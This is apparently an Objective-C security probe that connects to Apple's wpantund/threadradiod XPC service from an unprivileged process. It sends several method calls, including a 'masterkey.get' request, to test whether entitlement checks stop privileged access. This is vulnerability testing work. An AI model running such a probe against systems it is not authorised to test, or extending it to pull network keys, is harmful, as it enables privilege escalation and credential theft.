/*
 * threadrad_probe.m — Test threadradiod XPC entitlement bypass
 *
 * Connects to com.apple.wpantund.xpc from unprivileged context.
 * Tests whether fillmore method entitlement checks are enforced.
 *
 * Build: clang -framework Foundation -o threadrad_probe threadrad_probe.m
 * Run:   ./threadrad_probe
 */

#import <Foundation/Foundation.h>

static void testXPCConnection(NSString *serviceName) {
    printf("[*] Connecting to %s...\n", [serviceName UTF8String]);

    xpc_connection_t conn = xpc_connection_create_mach_service(
        [serviceName UTF8String], NULL, 0);

    if (!conn) {
        printf("[-] Failed to create connection\n");
        return;
    }

    __block BOOL gotReply = NO;
    __block BOOL gotError = NO;

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INVALID) {
            printf("[-] CONNECTION_INVALID — service rejected us\n");
            gotError = YES;
        } else if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
            printf("[!] CONNECTION_INTERRUPTED — service crashed or reset\n");
            gotError = YES;
        } else {
            printf("[+] Event: %s\n", xpc_copy_description(event));
        }
    });

    xpc_connection_resume(conn);

    // Test 1: Empty message (does it accept connection at all?)
    printf("[*] Test 1: Empty message...\n");
    xpc_object_t msg1 = xpc_dictionary_create(NULL, NULL, 0);
    xpc_connection_send_message_with_reply(conn, msg1, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                printf("[-] Test 1: Error reply\n");
            } else {
                printf("[+] Test 1 REPLY: %s\n", xpc_copy_description(reply));
            }
            gotReply = YES;
        });

    // Test 2: Try a status query (least-privileged operation)
    printf("[*] Test 2: Status query (method=status)...\n");
    xpc_object_t msg2 = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg2, "method", "status");
    xpc_connection_send_message_with_reply(conn, msg2, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                printf("[-] Test 2: Error reply\n");
            } else {
                printf("[+] Test 2 REPLY: %s\n", xpc_copy_description(reply));
            }
            gotReply = YES;
        });

    // Test 3: Try fillmore method namespace
    printf("[*] Test 3: fillmore.list...\n");
    xpc_object_t msg3 = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg3, "method", "fillmore.list");
    xpc_connection_send_message_with_reply(conn, msg3, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                printf("[-] Test 3: Error reply\n");
            } else {
                printf("[+] Test 3 REPLY: %s\n", xpc_copy_description(reply));
            }
            gotReply = YES;
        });

    // Test 4: Try getting masterkey (privileged operation — should be denied)
    printf("[*] Test 4: masterkey.get (PRIVILEGED — should fail if checks work)...\n");
    xpc_object_t msg4 = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg4, "method", "masterkey.get");
    xpc_connection_send_message_with_reply(conn, msg4, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                printf("[-] Test 4: Error (entitlement check working)\n");
            } else {
                printf("[!!!] Test 4 REPLY — MASTERKEY ACCESS FROM UNPRIV: %s\n",
                    xpc_copy_description(reply));
            }
            gotReply = YES;
        });

    // Test 5: NCP status (network co-processor)
    printf("[*] Test 5: ncp.status...\n");
    xpc_object_t msg5 = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg5, "method", "ncp.status");
    xpc_connection_send_message_with_reply(conn, msg5, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                printf("[-] Test 5: Error reply\n");
            } else {
                printf("[+] Test 5 REPLY: %s\n", xpc_copy_description(reply));
            }
            gotReply = YES;
        });

    // Run loop for 5 seconds to collect replies
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC),
        dispatch_get_main_queue(), ^{
            printf("\n[*] Timeout — done collecting replies\n");
            exit(0);
        });

    dispatch_main();
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        printf("=== threadradiod XPC Probe ===\n");
        printf("UID: %d  PID: %d\n\n", getuid(), getpid());

        // Primary service name from launchd plist
        testXPCConnection(@"com.apple.wpantund.xpc");
    }
    return 0;
}
